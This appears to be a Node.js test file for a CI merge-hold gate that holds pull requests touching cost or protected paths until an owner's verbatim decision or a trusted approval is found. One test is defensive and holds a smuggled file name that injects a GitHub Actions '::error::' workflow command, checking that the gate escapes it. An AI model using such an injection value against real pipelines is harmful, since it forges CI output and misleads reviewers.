// test-scope: docs/conventions/work-items.yaml
import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import { readFileSync, writeFileSync } from "node:fs";
import { join } from "node:path";
import { test } from "node:test";

import * as holdsModule from "./merge-holds.mjs";
import { CARRY_REFUSES, COMMENT_EDITED_QUERY, approvalCarry, ungatedSince, HOLD_PATH_CLASSES, HOLD_PATH_FLOOR, PULL_OPENED_QUERY, REVIEW_FLOOR, baseMergeCarry, baseMergesOnly, changeOf, mergedParents, costDecision, costHold, costNotices, decidedHead, decisionGaps, evidenceHold, fromRest, holds, laneChange, laneChangeIn, linkHold, main, passRefusalOf, pathHold, PIN_RE, pinHold, sameNetChange, unranHead, withPinEdit, diffFiles, needsDiff, DIFF, wholeCompare } from "./merge-holds.mjs";
import { tempDir } from "../lib/github-test-helpers.mjs";
import { chain, DIFF_TEXT, LISTED, modifiedAs, PAGE_TWO } from "./capped-compare.fixture.mjs";
import { runWithLateNonBlockingStdin } from "./race-stdin.fixture.mjs";
import { repoPath } from "../lib/github-repo-root.mjs";

const REPO = "owner/repo";
const LINK = "https://github.com/owner/repo/issues/40#issuecomment-7";
const PR_CREATED = "2026-10-22T10:00:00Z";
const HUMANS = new Set([5]);
const HEAD = "0123456789abcdef0123456789abcdef01234567";
const BASE = "89abcdef0123456789abcdef0123456789abcdef";
const OLD = "fedcba9876543210fedcba9876543210fedcba98";
const CHECKS = { "pr-review-hosted.yml": "PR Review / review-status", "pr-review-security-hosted.yml": "PR Review Security / review-status" };
const laneRun = (sha, at = "2026-10-22T11:00:00Z", { criteria = "cost", lane = "pr-review-hosted.yml", job = CHECKS[lane], notice = sha, created = "2026-10-22T10:30:00Z", repo = REPO } = {}) => ({
  lane,
  repo,
  sha,
  at,
  job,
  created,
  notes: [{ annotation_level: "notice", message: `claude-lane-hold lane=claude-review sha=${notice} criteria=${criteria} label=needs-human` }],
});
const push = (after, timestamp) => ({ after, timestamp, activity_type: "push", ref: "refs/heads/fix/cost" });
const newestFirst = (moves) => [...moves].sort((a, b) => Date.parse(b.timestamp) - Date.parse(a.timestamp));
const pushesOf = (runs) =>
  newestFirst(
    Object.entries(
      runs.reduce((first, run) => ({ ...first, [run.sha]: Math.min(first[run.sha] ?? Infinity, Date.parse(run.at)) }), {}),
    ).map(([sha, at]) => push(sha, new Date(at - 300_000).toISOString())),
  );
const TF = { filename: "infra/main.tf", status: "modified", patch: "@@ -1 +1 @@\n-a\n+b" };
const net = (...files) => ({ files });
const MAIN = "5".repeat(40);
const history = (sha, answer) => {
  if (answer === null || typeof answer !== "object" || "commits" in answer || !("files" in answer)) return answer;
  const commits = [{ sha: sha === HEAD ? OLD : sha, parents: [{ sha: MAIN }] }, ...(sha === HEAD ? [{ sha: HEAD, parents: [{ sha: OLD }, { sha: MAIN }] }] : [])];
  return { ...answer, commits, total_commits: commits.length };
};

const PROOF = '\n\nOwner, verbatim: "Approve it."';
const comment = (changes = {}) => ({
  issue_url: "https://api.github.com/repos/owner/repo/issues/40",
  user: { login: "owner-person", id: 5, type: "User" },
  performed_via_github_app: null,
  body: `**Decision recorded.** Cost: approve the larger runner for #99.${PROOF}`,
  node_id: "IC_7",
  created_at: "2026-10-22T12:00:00Z",
  ...changes,
});

function worldActivityResponse(ctx, page) {
  const label = page === 1 ? "activity" : `activity ${page}`;
  ctx.reads.push(label);
  if (ctx.fail === label) throw new Error("activity failed");
  if (!Array.isArray(ctx.activity)) return ctx.activity;
  const rows = ctx.activity.slice((page - 1) * 100, page * 100);
  const link = ctx.activity.length > page * 100 ? `<https://api.github.com/repositories/1/activity?per_page=100&after=c${page + 1}>; rel="next"` : null;
  return Object.defineProperty(rows, Symbol.for("github.link"), { value: link });
}

function worldSpecialRoute(ctx, path, headers) {
  if (headers?.Accept === DIFF) {
    const sha = /^\/repos\/owner\/repo\/compare\/[0-9a-f]{40}\.\.\.([0-9a-f]{40})$/.exec(path)?.[1];
    ctx.reads.push(`diff ${sha}`);
    if (!(sha in ctx.diffs)) throw new Error(`GET ${path} failed with status 404`);
    return { hit: true, value: ctx.diffs[sha] };
  }
  if (path === "/repos/owner/repo/pulls/99") {
    ctx.reads.push("pull 99");
    return { hit: true, value: { changed_files: ctx.changed } };
  }
  const moves = /^\/repos\/owner\/repo\/activity\?ref=refs%2Fheads%2Ffix%2Fcost&direction=desc&per_page=100(?:&after=c([0-9]+))?$/.exec(path);
  if (moves) return { hit: true, value: worldActivityResponse(ctx, Number(moves[1] ?? 1)) };
  const listed = /^\/repos\/owner\/repo\/contents\/\.github\/workflows\?ref=([0-9a-f]{40})$/.exec(path)?.[1];
  if (listed !== undefined) {
    ctx.reads.push(`listing ${listed}`);
    if (!(listed in ctx.listings)) throw new Error(`GET ${path} failed with status 404`);
    return { hit: true, value: structuredClone(ctx.listings[listed]) };
  }
  if (path.startsWith("/repos/owner/repo/git/ref/heads/")) {
    ctx.reads.push("ref");
    if (ctx.fail === "ref") throw new Error("ref failed");
    return { hit: true, value: { object: { sha: TIP } } };
  }
  const parent = new RegExp(`^/repos/owner/repo/compare/([0-9a-f]{40})\\.\\.\\.${TIP}$`).exec(path);
  if (parent) {
    ctx.reads.push(`base ${parent[1]}`);
    return { hit: true, value: { status: parent[1] === MAIN ? "ahead" : "diverged" } };
  }
  return { hit: false };
}

function worldCompareResponse(ctx, compare) {
  assert.equal(compare[1], TIP);
  if (!(compare[2] in ctx.answers)) throw new Error("no such commit");
  const answer = history(compare[2], ctx.answers[compare[2]]);
  if (!Array.isArray(answer?.commits)) return answer;
  const page = Number(compare[3] ?? 0);
  return { ...answer, commits: page ? answer.commits.slice((page - 1) * 100, page * 100) : answer.commits.slice(0, 250) };
}

function worldReadLabel(method, path, body, match) {
  if (body?.query === PULL_OPENED_QUERY) return "pull";
  if (body?.query === COMMENT_EDITED_QUERY) return "edited";
  if (match.listing) return `runs ${match.listing[1]}`;
  if (match.jobs) return `jobs ${match.jobs[1]}`;
  if (match.notes) return `notes ${match.notes[1]}`;
  if (match.compare) return `compare ${match.compare[2]}${match.compare[3] ? ` page ${match.compare[3]}` : ""}`;
  return `${method} ${path}`;
}

function worldFallbackResponse(ctx, read, body, match) {
  if (match.listing) {
    return { workflow_runs: ctx.runs.flatMap((run, i) => (run.lane === match.listing[1] ? [{ id: i + 1, head_sha: run.sha, created_at: run.created, head_repository: run.repo && { full_name: run.repo } }] : [])) };
  }
  if (match.jobs) {
    const run = ctx.runs[Number(match.jobs[1]) - 1];
    return { jobs: [{ id: Number(match.jobs[1]), name: run.job, completed_at: run.at }] };
  }
  if (match.notes) return ctx.runs[Number(match.notes[1]) - 1].notes;
  if (match.compare) return worldCompareResponse(ctx, match.compare);
  if (read === "pull") {
    assert.deepEqual(body.variables, { owner: "owner", name: "repo", number: 99 });
    return {
      data: {
        repository: {
          pullRequest: { createdAt: ctx.created, baseRefName: ctx.base, headRefName: "fix/cost", closingIssuesReferences: { totalCount: ctx.closing.length, nodes: ctx.closing } },
        },
      },
    };
  }
  if (read === "edited") {
    assert.deepEqual(body.variables, { id: "IC_7" });
    return { data: { node: ctx.node === undefined ? { lastEditedAt: null } : ctx.node } };
  }
  if (read === "GET /repos/owner/repo/issues/40") return ctx.target;
  assert.equal(read, "GET /repos/owner/repo/issues/comments/7");
  return ctx.row;
}

function world({
  row = comment(),
  closing = [{ number: 40, repository: { nameWithOwner: REPO } }],
  node,
  created = PR_CREATED,
  target = { number: 40 },
  fail,
  runs = [laneRun(HEAD)],
  compares = {},
  base = "main",
  activity = pushesOf(runs),
  listings = {},
  diffs = {},
  changed,
} = {}) {
  const reads = [];
  const answers = { ...Object.fromEntries(runs.map((run) => [run.sha, net(TF)])), ...compares };
  const ctx = { reads, answers, row, node, created, closing, target, fail, runs, base, activity, listings, diffs, changed };
  const github = async (method, path, body, headers) => {
    const special = worldSpecialRoute(ctx, path, headers);
    if (special.hit) return special.value;
    const match = {
      compare: /^\/repos\/owner\/repo\/compare\/(.+)\.\.\.([0-9a-f]{40})(?:\?per_page=100&page=([0-9]+))?$/.exec(path),
      listing: /^\/repos\/owner\/repo\/actions\/workflows\/([a-z-]+\.yml)\/runs\?event=pull_request&branch=fix%2Fcost&per_page=100&page=1$/.exec(path),
      jobs: /^\/repos\/owner\/repo\/actions\/runs\/([0-9]+)\/jobs\?filter=all&per_page=100&page=1$/.exec(path),
      notes: /^\/repos\/owner\/repo\/check-runs\/([0-9]+)\/annotations\?per_page=100&page=1$/.exec(path),
    };
    const read = worldReadLabel(method, path, body, match);
    reads.push(read);
    if (read === fail) throw new Error(`${read} failed`);
    return worldFallbackResponse(ctx, read, body, match);
  };
  return { github, reads };
}

const decide = (body = `Closes #40\n\nCost decision: ${LINK}\n`, options = {}) => {
  const { github, reads } = world(options);
  return costDecision(github, REPO, 99, body, HUMANS, options.head ?? HEAD).then((link) => ({ link, reads }));
};

test("an owner decision on the closing issue, linked from the body, clears the cost hold", async () => {
  const { link, reads } = await decide();
  assert.equal(link, LINK);
  assert.deepEqual(reads, [
    "pull",
    "GET /repos/owner/repo/issues/comments/7",
    "edited",
    "ref",
    "runs pr-review-hosted.yml",
    `compare ${HEAD}`,
    "jobs 1",
    "notes 1",
    "runs pr-review-security-hosted.yml",
    "activity",
  ]);
});

test("one on the pull request itself clears with no check against the pull request's time and no #number", async () => {
  const own = "https://github.com/owner/repo/pull/99#issuecomment-7";
  const row = comment({ issue_url: "https://api.github.com/repos/owner/repo/issues/99", created_at: "2026-10-21T09:00:00Z", body: `**Decision recorded.** Cost: approve it.${PROOF}`});
  assert.equal((await decide(own, { row, closing: [], runs: [laneRun(HEAD, "2026-10-21T08:00:00Z", { created: "2026-10-21T07:50:00Z" })] })).link, own);
  assert.equal((await decide(own, { row: { ...row, created_at: null }, closing: [] })).link, null);
});

test("one on the linked issue clears only when its text names the pull request", async () => {
  for (const text of ["for #99.", "(#99)", "#99", "see #99, then"]) {
    assert.equal((await decide(undefined, { row: comment({ body: `**Decision recorded.** Cost: approve ${text}${PROOF}` }) })).link, LINK, text);
  }
  for (const text of ["for another change.", "for #98.", "for #990.", "for owner/repo#99.", "for x#99.", "for pull 99.", "for &#99;", "for ##99."]) {
    assert.equal((await decide(undefined, { row: comment({ body: `**Decision recorded.** Cost: approve ${text}${PROOF}` }) })).link, null, text);
  }
});

test("with no closing issue, one on the issue the Refs line names counts the same way", async () => {
  const refs = `Refs: #40\n\nCost decision: ${LINK}\n`;
  assert.equal((await decide(refs, { closing: [] })).link, LINK);
  const unnamed = comment({ body: `**Decision recorded.** Cost: approve the larger runner.${PROOF}` });
  assert.equal((await decide(refs, { closing: [], row: unnamed })).link, null);
  for (const body of [`Refs: #41\n\n${LINK}`, `Refs: #40\nRefs: #41\n\n${LINK}`, `Refs: #40, #41\n\n${LINK}`, `\`\`\`\nRefs: #40\n\`\`\`\n\n${LINK}`, `<!-- Refs: #40 -->\n\n${LINK}`]) {
    assert.equal((await decide(body, { closing: [] })).link, null, body);
  }
  assert.equal((await decide(refs, { closing: [{ number: 12, repository: { nameWithOwner: REPO } }] })).link, null);
});

test("a Refs number that names a pull request, or cannot be read, consults no issue", async () => {
  const refs = `Refs: #40\n\nCost decision: ${LINK}\n`;
  const { link, reads } = await decide(refs, { closing: [], target: { number: 40, pull_request: { url: "x" } } });
  assert.equal(link, null);
  assert.deepEqual(reads, ["pull", "GET /repos/owner/repo/issues/40"]);
  assert.equal((await decide(refs, { closing: [], target: { number: 41 } })).link, null);
  assert.equal((await decide(refs, { closing: [], fail: "GET /repos/owner/repo/issues/40" })).link, null);
  const own = "https://github.com/owner/repo/pull/99#issuecomment-7";
  const row = comment({ issue_url: "https://api.github.com/repos/owner/repo/issues/99", body: `**Decision recorded.** Cost: approve it.${PROOF}`});
  const mine = await decide(`Refs: #40\n\n${own}\n`, { closing: [], row, target: { number: 40, pull_request: {} } });
  assert.equal(mine.link, own);
  assert.ok(!mine.reads.includes("GET /repos/owner/repo/issues/40"));
});

test("a body with no covering link reads nothing", async () => {
  for (const body of ["Closes #40", LINK.replace("owner/repo", "evil/repo"), `Closes #40\n<!-- ${LINK} -->\n`, `Closes #40\n<!--\n${LINK}\n`]) {
    const { link, reads } = await decide(body);
    assert.equal(link, null, body);
    assert.deepEqual(reads, [], body);
  }
});

test("each failing condition of the gate's rule clears nothing", async () => {
  const cases = {
    "a decision on another issue": { closing: [{ number: 12, repository: { nameWithOwner: REPO } }] },
    "two closing issues": {
      closing: [
        { number: 40, repository: { nameWithOwner: REPO } },
        { number: 41, repository: { nameWithOwner: REPO } },
      ],
    },
    "a closing issue in another repository": { closing: [{ number: 40, repository: { nameWithOwner: "evil/repo" } }] },
    "a comment not on the linked issue": { row: comment({ issue_url: "https://api.github.com/repos/owner/repo/issues/41" }) },
    "a person not on the trusted-actor list": { row: comment({ user: { login: "someone", id: 6, type: "User" } }) },
    "a bot": { row: comment({ user: { login: "owner-person", id: 5, type: "Bot" } }) },
    "posted through an App": { row: comment({ performed_via_github_app: { slug: "cursor" } }) },
    edited: { node: { lastEditedAt: "2026-10-22T13:00:00Z" } },
    "a null node": { node: null },
    "no lastEditedAt key": { node: {} },
    "no decision line": { row: comment({ body: "Sounds fine to me." }) },
    "a quoted decision": { row: comment({ body: "> **Decision recorded.** Cost: quoted" }) },
    "no cost marker": { row: comment({ body: "**Decision recorded.** Option 2." }) },
    "a cost marker on the next line": { row: comment({ body: "**Decision recorded.**\nCost: approve it." }) },
    "a decision older than the pull request": { row: comment({ created_at: "2026-10-21T09:00:00Z" }) },
    "a decision at the pull request's creation": { row: comment({ created_at: PR_CREATED }) },
    "no comment time": { row: comment({ created_at: null }) },
    "no pull request time": { created: "" },
    "an unreadable pull request": { fail: "pull" },
    "an unreadable comment": { fail: "GET /repos/owner/repo/issues/comments/7" },
    "an unreadable edit time": { fail: "edited" },
  };
  for (const [name, options] of Object.entries(cases)) {
    assert.equal((await decide(undefined, options)).link, null, name);
  }
});

test("a decision line after leading blank lines still counts", async () => {
  assert.equal((await decide(undefined, { row: comment({ body: `\n  **Decision recorded.**\tCost: yes for #99${PROOF}` }) })).link, LINK);
});

test("a cost decision clears only with a verbatim owner quote, and says when it lacks one", async () => {
  const lacks = async (body) => {
    const missing = [];
    const { github } = world({ row: comment({ body }) });
    const link = await costDecision(github, REPO, 99, `Closes #40\n\n${LINK}`, HUMANS, HEAD, github, missing);
    return { link, missing };
  };
  const line = "**Decision recorded.** Cost: approve it for #99.";
  const quote = 'Owner, verbatim: "Approve it."';
  assert.deepEqual(await lacks(`${line}\n${quote}`), { link: LINK, missing: [] });
  for (const text of ['Owner\'s answer, verbatim: "yes go w/ recommendations"', 'Owner, typed in a session, verbatim: "Go with recommendations."']) {
    assert.equal((await lacks(`${line}\n${text}`)).link, LINK, text);
  }
  const noQuote = await lacks(line);
  assert.equal(noQuote.link, null);
  assert.equal(noQuote.missing.length, 1);
  assert.match(noQuote.missing[0], /verbatim/);
  for (const text of ['verbatim: ""', 'verbatim: "  "', "verbatim: yes", 'verbatim:\n"yes"', `<!-- ${quote} -->`, 'Owner, quoted: "yes"', 'The owner, verbatim as typed: "yes"']) {
    assert.equal((await lacks(`${line}\n${text}`)).link, null, text);
  }
  const missing = [];
  const { github } = world({ row: comment({ body: line, performed_via_github_app: { slug: "x" } }) });
  assert.equal(await costDecision(github, REPO, 99, `Closes #40\n\n${LINK}`, HUMANS, HEAD, github, missing), null);
  assert.deepEqual(missing, []);
});

test("the quote only tightens: with it present, every older failing condition still holds", async () => {
  for (const [name, options] of Object.entries({
    "posted through an App": { row: comment({ performed_via_github_app: { slug: "cursor" } }) },
    edited: { node: { lastEditedAt: "2026-10-22T13:00:00Z" } },
    "a bot": { row: comment({ user: { login: "owner-person", id: 5, type: "Bot" } }) },
    "someone not listed": { row: comment({ user: { login: "someone", id: 6, type: "User" } }) },
    "no cost marker": { row: comment({ body: `**Decision recorded.** Option 2.${PROOF}` }) },
  })) {
    assert.match(comment(options.row ?? {}).body, /verbatim: "/, name);
    assert.equal((await decide(undefined, options)).link, null, name);
  }
  assert.equal((await decide()).link, LINK);
  assert.equal((await decide(undefined, { row: comment({ body: "**Decision recorded.** Cost: approve the larger runner for #99." }) })).link, null);
});

test("decisionGaps reads outside HTML comments and names each gap once", () => {
  assert.deepEqual(decisionGaps('x\nverbatim: "y"'), []);
  assert.equal(decisionGaps('<!-- verbatim: "y" -->').length, 1);
  assert.equal(decisionGaps(null).length, 1);
});

test("the cost hold's reason names what the linked decision comment lacks", () => {
  const [reason] = holds(["infra/main.tf"], [], [], null, true, ["a verbatim quote"]);
  assert.match(reason, /the owner's words quoted verbatim/);
  assert.match(reason, /the linked decision comment lacks a verbatim quote$/);
  assert.doesNotMatch(holds(["infra/main.tf"], [], [], null)[0], /lacks/);
  assert.deepEqual(holds(["infra/main.tf"], [], [], LINK), []);
});

test("costHold holds a cost path, case-folded, until a decision", () => {
  for (const path of ["Pulumi.yaml", "infra/pulumi.Dev.yaml", "infra/.x/main.TF", "a.tfvars", "deploy/main.bicep", "deploy/main.bicepparam"]) {
    assert.match(costHold([path], null), new RegExp(`it changes ${path.replaceAll(".", "\\.")}, a cost path`), path);
    assert.equal(costHold([path], LINK), null, path);
  }
  assert.equal(costHold(["docs/a.md", "plugins/multi-agent/reference/defaults.yaml", "Pulumi.md"], null), null);
  assert.equal(costHold(null, null), null);
});

const BASELINE = "docs/upstream/baseline.json";
const SWITCHES_ON = Object.freeze({ PATH_HOLDS: "true", PIN_HOLDS: "true", VERIFY_APPROVAL_LIFT: "true" });
function ci(files, { reviews = [], body = "Closes #40", options, denied = [], head = HEAD, queue, pull, baselineFile = BASELINE, switches = SWITCHES_ON } = {}) {
  const dir = tempDir("merge-holds-");
  const env = { ...switches, ...(pull === undefined ? {} : { BABYSIT_VERIFY_PULL: join(dir, "pull"), LANES_APP_ID: "9", ...(baselineFile === null ? {} : { BASELINE_FILE: baselineFile }) }) };
  if (pull !== undefined) {
    writeFileSync(join(dir, "pull"), JSON.stringify(pull));
  }
  writeFileSync(join(dir, "body"), body);
  writeFileSync(join(dir, "discussion"), reviews.map((row) => JSON.stringify(row)).join("\n"));
  writeFileSync(join(dir, "actors"), JSON.stringify({ actors: [{ kind: "human", login: "owner-person", id: 5 }] }));
  writeFileSync(join(dir, "files"), files.map((row) => JSON.stringify(typeof row === "string" ? [row] : row)).join("\n"));
  writeFileSync(join(dir, "denied"), JSON.stringify(denied));
  const argv = ["99", ...["body", "discussion", "files", "denied", "actors"].map((name) => join(dir, name)), head];
  if (queue) {
    const text = (value) => (typeof value === "string" ? value : JSON.stringify(value));
    writeFileSync(join(dir, "verdicts"), queue.verdicts.map(text).join("\n"));
    writeFileSync(join(dir, "link"), text(queue.link));
    argv.push(join(dir, "verdicts"), join(dir, "link"));
    if (queue.evidence !== undefined) {
      writeFileSync(join(dir, "evidence"), text(queue.evidence));
      argv.push(join(dir, "evidence"));
    }
  }
  const { github } = world(options);
  const lines = [];
  const log = console.log;
  console.log = (line) => lines.push(line);
  return main(argv, { env: { GITHUB_REPOSITORY: REPO, BASE_SHA: BASE, ...env }, github }).then(
    (code) => {
      console.log = log;
      return { code, out: lines.join("\n") };
    },
    (error) => {
      console.log = log;
      throw error;
    },
  );
}
const approve = { user: { login: "owner-person", id: 5, type: "User" }, state: "APPROVED", commit_id: HEAD, submitted_at: "2026-10-23T11:00:00Z" };

const FLOOR_FILES = [
  "plugins/source-control/skills/babysit-prs/scripts/babysit_verify_evidence.py",
  ".github/actions/request-lane-token/action.yml",
  ".github/actions/Request-Lane-Token/index.mjs",
  ".github/actions/check-trusted-trigger/check-trusted-trigger.mjs",
  ".github/actions/check-kill-switch/check-kill-switch.mjs",
  ".github/actions/log-api-budget/rate-guard.mjs",
  ".github/actions/log-api-budget/rate-limits.json",
  ".github/CODEOWNERS",
  "plugins/foo/codeowners",
  ".gitmodules",
  "vendor/sub/.gitmodules",
  ".github/scripts/pr-merge/merge-holds.mjs",
  ".github/scripts/lib/default-branch-tip.mjs",
  ".github/scripts/pr-merge/head-ref-map.mjs",
  ".github/scripts/pr-merge/rotation.mjs",
  ".github/scripts/pr-require-checks/rate-stop.bash",
  ".github/scripts/pr-require-checks/retry-call.bash",
  "plugins/source-control/skills/babysit-prs/scripts/babysit_merge.py",
  "plugins/source-control/skills/babysit-prs/scripts/babysit_merge_policy.py",
  "plugins/source-control/skills/babysit-prs/scripts/diff_risk.py",
  "plugins/source-control/skills/babysit-prs/scripts/babysit_review_evidence.py",
  "docs/conventions/pr-pipeline.yaml",
];
const ENFORCEMENT_FILES = [
  "plugins/source-control/skills/babysit-prs/scripts/babysit_whole_review.py",
  "plugins/source-control/skills/babysit-prs/scripts/babysit_gh.py",
  ".github/scripts/lib/retry-fetch.mjs",
  ".github/scripts/lib/lane-hold-marker.mjs",
  ".github/scripts/pr-unblock/dependency-classify.mjs",
  ".github/scripts/lib/github-git-api.mjs",
  ".github/scripts/lib/cdn-paths.mjs",
  ".github/scripts/lib/run-main.mjs",
  ".github/scripts/lib/github-rest.mjs",
  ".github/scripts/maintenance-reconcile-lost-runs/infra-failure.mjs",
];
test("the floor's enforcement globs are the merge gate's, every other one holds here", () => {
  assert.deepEqual(REVIEW_FLOOR, HOLD_PATH_CLASSES.filter(([, kind]) => kind === "enforcement").map(([glob]) => glob));
  assert.deepEqual(HOLD_PATH_FLOOR, HOLD_PATH_CLASSES.filter(([, kind]) => kind !== "enforcement").map(([glob]) => glob));
  assert.deepEqual([...new Set(HOLD_PATH_CLASSES.map(([, kind]) => kind))].sort(), ["enforcement", "gate", "trust"]);
  for (const path of ENFORCEMENT_FILES) {
    assert.ok(REVIEW_FLOOR.includes(path), path);
    assert.equal(pathHold([path], []), null, path);
  }
});
test("ci-status leaves an enforcement path to the merge gate's security review", async () => {
  for (const path of ENFORCEMENT_FILES) {
    const passed = await ci([{ filename: path, status: "modified" }]);
    assert.equal(passed.code, 0, `${path}: ${passed.out}`);
  }
  const both = await ci([{ filename: ENFORCEMENT_FILES[0], status: "modified" }, { filename: ".github/scripts/pr-merge/rotation.mjs", status: "modified" }]);
  assert.equal(both.code, 1, both.out);
  assert.ok(both.out.includes("it changes .github/scripts/pr-merge/rotation.mjs, a hold path"), both.out);
});
test("a held file name from the PR head cannot start its own workflow command line", async () => {
  const held = await ci([{ filename: ".github/actions/request-lane-token/a%\n::error::forged", status: "modified" }]);
  assert.equal(held.code, 1, held.out);
  assert.doesNotMatch(held.out, /^::error::forged/m);
  assert.ok(held.out.includes(".github/actions/request-lane-token/a%25%0A::error::forged"), held.out);
});

test("with merge.diff-check.path-holds absent, unreadable or false, no path holds, an unread list included, and each skip is logged", async () => {
  const path = ".github/scripts/pr-merge/rotation.mjs";
  for (const switches of [{}, { PATH_HOLDS: "false" }, { PATH_HOLDS: "" }, { PATH_HOLDS: "yes" }]) {
    const passed = await ci([{ filename: path, status: "modified" }], { switches });
    assert.equal(passed.code, 0, `${JSON.stringify(switches)}: ${passed.out}`);
    assert.ok(passed.out.includes(`#99: path holds are off (merge.diff-check.path-holds), so nothing holds it for this: it changes ${path}, a hold path.`), passed.out);
  }
  assert.equal(holdsModule.pathHoldKind(null, null, false), null, "an unread file and hold-path list hold nothing while off");
  assert.equal(holdsModule.pathHoldKind([path], [], false), null);
  assert.equal(holdsModule.pathHoldKind(null, [], true)?.kind, "unread", "on, an unread file list still holds");
});

test("ci-status holds each floor path with no configured glob, until a trusted person approves the head", async () => {
  for (const path of FLOOR_FILES) {
    const held = await ci([{ filename: path, status: "modified" }]);
    assert.equal(held.code, 1, `${path}: ${held.out}`);
    assert.ok(held.out.includes(`it changes ${path}, a hold path`), `${path}: ${held.out}`);
    const approved = await ci([{ filename: path, status: "modified" }], { reviews: [approve] });
    assert.equal(approved.code, 0, `${path}: ${approved.out}`);
    assert.match(approved.out, /owner-person approved this head, which lifts its hold path/);
  }
  const renamed = await ci([["docs/x.md", ".github/actions/check-kill-switch/action.yml", "renamed"]]);
  assert.equal(renamed.code, 1, renamed.out);
});

test("ci-status holds no other trusted path or manifest change, only a configured denied path", async () => {
  for (const path of [
    "plugins/foo/.claude-plugin/plugin.json",
    ".claude-plugin/marketplace.json",
    "docs/conventions/pr-pipeline/README.md",
    ".github/standards/trusted-actors/README.md",
    ".github/standards/trusted-actors/trusted-actors.schema.json",
    ".github/actions/log-api-budget/action.yml",
    ".github/actions/log-api-budget/rate-guard.test.mjs",
    ".github/actions/check-trusted-trigger-x/a.mjs",
    ".github/scripts/pr-unblock/other.mjs",
    "docs/CODEOWNERS.md",
  ]) {
    const passed = await ci([{ filename: path, status: "modified" }]);
    assert.equal(passed.code, 0, `${path}: ${passed.out}`);
    assert.match(passed.out, /no hold path\./);
  }
  const held = await ci([{ filename: "docs/held.md", status: "modified" }], { denied: ["docs/held.md"] });
  assert.equal(held.code, 1);
  assert.match(held.out, /it changes docs\/held\.md, a hold path/);
});

test("ci-status holds no change to the retired synced trusted-actor list path: the list is read from standards", async () => {
  const path = ".github/standards/trusted-actors/trusted-actors.json";
  for (const change of [{ filename: path, status: "modified" }, { filename: path, status: "added" }, [path, ".github/standards/trusted-actors/old.json", "renamed"]]) {
    const passed = await ci([change]);
    assert.equal(passed.code, 0, passed.out);
    assert.match(passed.out, /no hold path\./);
  }
});

test("ci-status holds on no body text or member comment; a hold path still holds", async () => {
  const body = "Closes #40\n\nHold: wait for the release.\n\ndo not merge";
  const veto = { id: 1, user: { login: "kyle", id: 7, type: "User" }, author_association: "MEMBER", created_at: "2026-10-23T10:00:00Z", body: "Please do not merge this yet." };
  const written = await ci(["docs/a.md"], { body, reviews: [veto] });
  assert.equal(written.code, 0, written.out);
  assert.match(written.out, /^#99: no member veto and no hold path\.$/m);
  const pathed = await ci(["docs/held.md"], { body, reviews: [veto], denied: ["docs/held.md"] });
  assert.equal(pathed.code, 1, pathed.out);
  assert.match(pathed.out, /it changes docs\/held\.md, a hold path/);
});

test("ci-status holds a cost path that an approval does not lift, and the owner's decision does", async () => {
  const held = await ci(["infra/main.tf"]);
  assert.equal(held.code, 1);
  assert.match(held.out, /it changes infra\/main\.tf, a cost path/);
  const approved = await ci(["infra/main.tf"], { reviews: [approve] });
  assert.equal(approved.code, 1);
  assert.match(approved.out, /a cost path/);
  const decided = await ci(["infra/main.tf"], { body: `Closes #40\n\n${LINK}` });
  assert.equal(decided.code, 0, decided.out);
  assert.match(decided.out, /no hold path\./);
  assert.equal((await ci(["infra/main.tf"], { body: `Closes #40\n\n${LINK}`, options: { node: { lastEditedAt: "2026-10-22T13:00:00Z" } } })).code, 1);
});

test("ci-status lifts a cost hold for the head the decision decided, and re-holds a later head with a change of its own", async () => {
  const own = "https://github.com/owner/repo/pull/99#issuecomment-7";
  const row = comment({ issue_url: "https://api.github.com/repos/owner/repo/issues/99", body: `**Decision recorded.** Cost: approve it.${PROOF}`});
  const body = `Closes #40\n\n${own}`;
  assert.equal((await ci(["infra/main.tf"], { body, options: { row } })).code, 0);
  const later = await ci(["infra/main.tf"], { body, options: { row, runs: [laneRun(OLD)], compares: { [OLD]: net(TF), [HEAD]: net(TF, { filename: "infra/b.tf", status: "added", patch: "@@ -0,0 +1 @@\n+c" }) } } });
  assert.equal(later.code, 1, later.out);
  assert.match(later.out, /a cost path/);
  const unnamed = await ci(["infra/main.tf"], { body: `Closes #40\n\n${LINK}`, options: { row: comment({ body: `**Decision recorded.** Cost: approve it.${PROOF}`}) } });
  assert.equal(unnamed.code, 1);
  assert.match(unnamed.out, /on its linked issue naming this pull request/);
});

const later = (compares, options = {}) => decide(undefined, { runs: [laneRun(OLD)], compares, ...options });

test("a base merge after the decision carries it, and a pull request commit after it re-holds", async () => {
  assert.equal((await later({ [OLD]: net(TF), [HEAD]: net(TF) })).link, LINK);
  const commit = await later({ [OLD]: net(TF), [HEAD]: net(TF, { filename: "scripts/run.sh", status: "modified", patch: "@@ -1 +1 @@\n-x\n+y" }) });
  assert.equal(commit.link, null);
  assert.deepEqual(commit.reads.slice(-4), ["activity", `compare ${OLD}`, `compare ${HEAD}`, `base ${MAIN}`]);
  assert.equal(commit.reads.filter((read) => read === "ref").length, 1);
});

test("a base merge with the same net change carries whatever order the files list in, and a rebase or a non-merge commit does not", async () => {
  const doc = { filename: "docs/a.md", status: "added", patch: "@@ -0,0 +1 @@\n+a" };
  assert.equal((await later({ [OLD]: net(TF, doc), [HEAD]: net(doc, TF) })).link, LINK);
  assert.equal((await later({ [OLD]: net(TF, doc), [HEAD]: net(TF) })).link, null);
  const rebased = { ...net(TF), commits: [{ sha: "6".repeat(40), parents: [{ sha: MAIN }] }, { sha: HEAD, parents: [{ sha: "6".repeat(40) }] }], total_commits: 2 };
  assert.equal((await later({ [OLD]: net(TF), [HEAD]: rebased })).link, null);
  const plain = { ...net(TF), commits: [{ sha: OLD, parents: [{ sha: MAIN }] }, { sha: HEAD, parents: [{ sha: OLD }] }], total_commits: 2 };
  assert.equal((await later({ [OLD]: net(TF), [HEAD]: plain })).link, null);
});

test("a conflict resolution, a rename or a status change that alters the net change re-holds", async () => {
  for (const [name, changed] of Object.entries({
    "an edited patch": { ...TF, patch: "@@ -1 +1 @@\n-a\n+c" },
    "a rename": { ...TF, status: "renamed", previous_filename: "infra/old.tf" },
    "a status": { ...TF, status: "added" },
  })) {
    assert.equal((await later({ [OLD]: net(TF), [HEAD]: net(changed) })).link, null, name);
  }
});

test("a compare of 300 files or more whose diff does not read, a file with no patch, a filename listed twice, an unusable base name or a failed read carries nothing", async () => {
  const many = (n) => net(...Array.from({ length: n }, (_, i) => ({ filename: `f${i}`, status: "added", patch: "+x" })));
  assert.equal((await later({ [OLD]: many(299), [HEAD]: many(299) })).link, LINK);
